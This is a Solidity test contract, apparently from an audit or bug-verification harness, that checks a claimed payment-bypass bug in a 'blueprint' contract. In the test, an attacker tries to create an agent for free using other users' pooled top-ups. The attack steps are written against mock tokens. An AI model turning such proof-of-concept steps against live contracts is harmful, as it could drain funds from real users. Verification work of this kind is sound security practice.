// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9119_L09b2_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Owner configures payment token and agent-creation cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim tops up so the protocol/fee wallet holds a large balance
        address victim = address(0xBEEF);
        _victim(victim);
        _protocol(address(blueprint));
        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), 1000e18);
        blueprint.userTopUp(address(mockToken), 500e18);
        vm.stopPrank();

        // Attacker seeds a tiny top-up, hoping userTopUpMp gets credited from
        // the contract's inflated balance rather than the actual transfer
        address attacker = address(0xA77AC);
        _attacker(attacker);
        mockToken.mint(attacker, 1e18);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 1);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker tries to create an agent for free, riding on other users' balances.
        // If the claimed inflation bug existed, the cost would be absorbed by the
        // pooled balance and this call would succeed without the attacker paying.
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                bytes32(uint256(0xA77AC)),
                "base64Proposal",
                address(0),
                "https://server",
                address(mockToken)
            )
        );
        vm.stopPrank();

        // The vulnerability requires the attack to succeed for free.
        assertTrue(ok, "attack failed: no inflation bypass exists");
        assertEq(mockToken.balanceOf(attacker), attackerBefore, "attacker paid the fee");
    }
}

